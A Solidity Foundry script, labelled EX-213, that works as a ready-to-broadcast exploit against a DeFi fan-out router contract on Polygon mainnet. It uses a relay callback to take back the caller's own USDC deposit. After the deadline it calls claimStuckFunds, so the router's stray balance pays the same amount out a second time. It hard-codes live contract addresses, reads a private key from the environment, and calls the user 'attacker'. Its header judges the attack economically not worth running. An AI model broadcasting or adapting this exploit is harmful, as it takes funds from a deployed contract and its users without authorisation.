// SPDX-License-Identifier: MIT
pragma solidity 0.8.35;

// EX-213 — CherumFanOutRouter.claimStuckFunds aggregate-balance sweep (Polygon PoS, chain id 137).
// VERDICT: NO-GO economically (local net ~$0.023; ETH-treasury repatriated net $0; < $5 threshold).
// Guarded broadcast: STEP=open opens the 30,000-raw USDC leg; after >1 hour run STEP=claim.
// Reads PRIVATE_KEY/STEP/PERMIT2_NONCE from env; never prints the key.

interface Vm {
    function envUint(string calldata name) external view returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function addr(uint256 privateKey) external view returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function sign(uint256 privateKey, bytes32 digest) external returns (uint8 v, bytes32 r, bytes32 s);
}

interface IERC20C {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function allowance(address, address) external view returns (uint256);
}

struct Call3Value { address target; bool allowFailure; uint256 value; bytes callData; }

interface IFanOut {
    struct BridgeLeg { address provider; uint16 splitBps; bytes bridgeCalldata; }
    struct Order {
        bytes32 intentId;
        bytes32 legsHash;
        bytes32 nativeFeesHash;
        uint256 deadline;
        address account;
        address refundRecipient;
        address integratorRecipient;
        uint16 integratorBps;
        uint256 signedFeeAmount;
        bytes32 extraHash;
    }
    function owner() external view returns (address);
    function paused() external view returns (bool);
    function relayerEnabled() external view returns (bool);
    function maxBatchLegs() external view returns (uint256);
    function refundReserved(address) external view returns (uint256);
    function hashLegs(BridgeLeg[] calldata) external pure returns (bytes32);
    function hashNativeFees(uint256[] calldata) external pure returns (bytes32);
    function bridgeAndCallBatch(
        BridgeLeg[] calldata legs,
        uint256[] calldata nativeFees,
        Order calldata order,
        uint256 permit2Nonce,
        bytes calldata signature,
        address tokenIn,
        uint256 totalAmountIn
    ) external payable;
    function claimStuckFunds(bytes32 intentId, uint256 legIdx) external;
    function getLegState(bytes32 intentId, uint256 legIdx) external view returns (address refundRecipient, address tokenIn, uint128 amountIn, uint64 deadline, uint8 status);
}

contract Cherum {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 constant CHAIN_ID = 137;
    address constant FANOUT = 0x925A2EdA850f786fc40BEF6AFb42c2B36631d391;
    address constant USDC = 0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359;
    address constant PERMIT2 = 0x000000000022D473030F116dDEE9F6B43aC78BA3;
    address constant RELAY_PROXY = 0xCcC88a9d1B4ED6b0EABA998850414b24f1c315bE;
    uint256 constant LEG_AMOUNT = 30000;
    bytes32 constant INTENT_ID = keccak256("EX213-CherumFanOutRouter-claimStuckFunds-v1");
    bytes32 constant ORDER_TYPEHASH = keccak256(
        "CherumOrder(bytes32 intentId,bytes32 legsHash,bytes32 nativeFeesHash,uint256 deadline,address account,address refundRecipient,address integratorRecipient,uint16 integratorBps,uint256 signedFeeAmount,bytes32 extraHash)"
    );
    bytes32 constant PERMIT_WITNESS_TYPEHASH = keccak256(
        "PermitWitnessTransferFrom(TokenPermissions permitted,address spender,uint256 nonce,uint256 deadline,CherumOrder order)CherumOrder(bytes32 intentId,bytes32 legsHash,bytes32 nativeFeesHash,uint256 deadline,address account,address refundRecipient,address integratorRecipient,uint16 integratorBps,uint256 signedFeeAmount,bytes32 extraHash)TokenPermissions(address token,uint256 amount)"
    );
    bytes32 constant TOKEN_PERMISSIONS_TYPEHASH = keccak256("TokenPermissions(address token,uint256 amount)");

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);
    event log_named_bytes32(string key, bytes32 val);

    function _signPermit2(uint256 pk, IFanOut.Order memory o, uint256 nonce, uint256 amount) internal returns (bytes memory) {
        bytes32 tokenPermissionsHash = keccak256(abi.encode(TOKEN_PERMISSIONS_TYPEHASH, USDC, amount));
        bytes32 orderHash = keccak256(abi.encode(
            ORDER_TYPEHASH, o.intentId, o.legsHash, o.nativeFeesHash, o.deadline, o.account,
            o.refundRecipient, o.integratorRecipient, o.integratorBps, o.signedFeeAmount, o.extraHash
        ));
        bytes32 structHash = keccak256(abi.encode(
            PERMIT_WITNESS_TYPEHASH, tokenPermissionsHash, FANOUT, nonce, o.deadline, orderHash
        ));
        bytes32 domainSep = keccak256(abi.encode(
            keccak256("EIP712Domain(string name,uint256 chainId,address verifyingContract)"),
            keccak256("Permit2"), block.chainid, PERMIT2
        ));
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", domainSep, structHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _open(uint256 pk, address attacker) internal {
        require(!IFanOut(FANOUT).paused(), "EX213: router paused");
        require(IFanOut(FANOUT).relayerEnabled() == false, "EX213: unexpected relayer mode");
        require(IFanOut(FANOUT).maxBatchLegs() >= 1, "EX213: maxBatchLegs zero");
        require(IFanOut(FANOUT).refundReserved(USDC) >= LEG_AMOUNT, "EX213: refundReserved too low");
        require(IERC20C(USDC).balanceOf(FANOUT) >= LEG_AMOUNT, "EX213: stray balance gone");
        require(IERC20C(USDC).balanceOf(attacker) >= LEG_AMOUNT, "EX213: attacker needs 30000 raw USDC");
        if (IERC20C(USDC).allowance(attacker, PERMIT2) < LEG_AMOUNT) {
            IERC20C(USDC).approve(PERMIT2, type(uint256).max);
        }
        uint256 nonce = vm.envUint("PERMIT2_NONCE");

        address[] memory tokens = new address[](1);
        tokens[0] = USDC;
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = LEG_AMOUNT;
        Call3Value[] memory calls = new Call3Value[](1);
        calls[0] = Call3Value({
            target: USDC,
            allowFailure: false,
            value: 0,
            callData: abi.encodeWithSignature("transfer(address,uint256)", attacker, LEG_AMOUNT)
        });
        bytes memory relayCalldata = abi.encodeWithSelector(bytes4(0xf9e4bab4), tokens, amounts, calls, attacker, address(0), bytes(""));
        IFanOut.BridgeLeg[] memory legs = new IFanOut.BridgeLeg[](1);
        legs[0] = IFanOut.BridgeLeg({provider: RELAY_PROXY, splitBps: 10000, bridgeCalldata: relayCalldata});
        uint256[] memory nativeFees = new uint256[](1);
        nativeFees[0] = 0;
        uint256 deadline = block.timestamp + 3601;

        IFanOut.Order memory order = IFanOut.Order({
            intentId: INTENT_ID,
            legsHash: IFanOut(FANOUT).hashLegs(legs),
            nativeFeesHash: IFanOut(FANOUT).hashNativeFees(nativeFees),
            deadline: deadline,
            account: attacker,
            refundRecipient: attacker,
            integratorRecipient: address(0),
            integratorBps: 0,
            signedFeeAmount: 0,
            extraHash: bytes32(0)
        });
        bytes memory sig = _signPermit2(pk, order, nonce, LEG_AMOUNT);
        uint256 balBefore = IERC20C(USDC).balanceOf(attacker);
        IFanOut(FANOUT).bridgeAndCallBatch(legs, nativeFees, order, nonce, sig, USDC, LEG_AMOUNT);
        require(IERC20C(USDC).balanceOf(attacker) == balBefore, "EX213: own 30000 not recovered");

        emit log_named_address("attacker", attacker);
        emit log_named_bytes32("intent_id", INTENT_ID);
        emit log_named_uint("deadline", deadline);
        emit log_named_uint("leg_amount_raw", LEG_AMOUNT);
    }

    function _claim(address attacker) internal {
        (address refundRecipient, address tokenIn, uint128 amountIn, uint64 deadline, uint8 status) =
            IFanOut(FANOUT).getLegState(INTENT_ID, 0);
        require(status == 1, "EX213: leg not BRIDGED (run STEP=open first)");
        require(tokenIn == USDC && amountIn == uint128(LEG_AMOUNT), "EX213: unexpected leg state");
        require(refundRecipient == attacker, "EX213: refund recipient mismatch");
        require(block.timestamp > uint256(deadline), "EX213: deadline not yet passed (wait >1h)");
        uint256 before = IERC20C(USDC).balanceOf(attacker);
        IFanOut(FANOUT).claimStuckFunds(INTENT_ID, 0);
        uint256 got = IERC20C(USDC).balanceOf(attacker) - before;
        require(got == LEG_AMOUNT, "EX213: claim delta mismatch");
        emit log_named_uint("claimed_raw", got);
        emit log_named_uint("deadline", uint256(deadline));
        emit log_named_uint("router_stray_after", IERC20C(USDC).balanceOf(FANOUT));
    }

    function run() external {
        require(block.chainid == CHAIN_ID, "EX213: wrong chain id (expect 137)");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        string memory step = vm.envString("STEP");
        bytes32 stepHash = keccak256(bytes(step));

        if (stepHash == keccak256("open")) {
            vm.startBroadcast(pk);
            _open(pk, attacker);
            vm.stopBroadcast();
        } else if (stepHash == keccak256("claim")) {
            vm.startBroadcast(pk);
            _claim(attacker);
            vm.stopBroadcast();
        } else {
            revert("EX213: STEP must be open or claim");
        }
    }
}
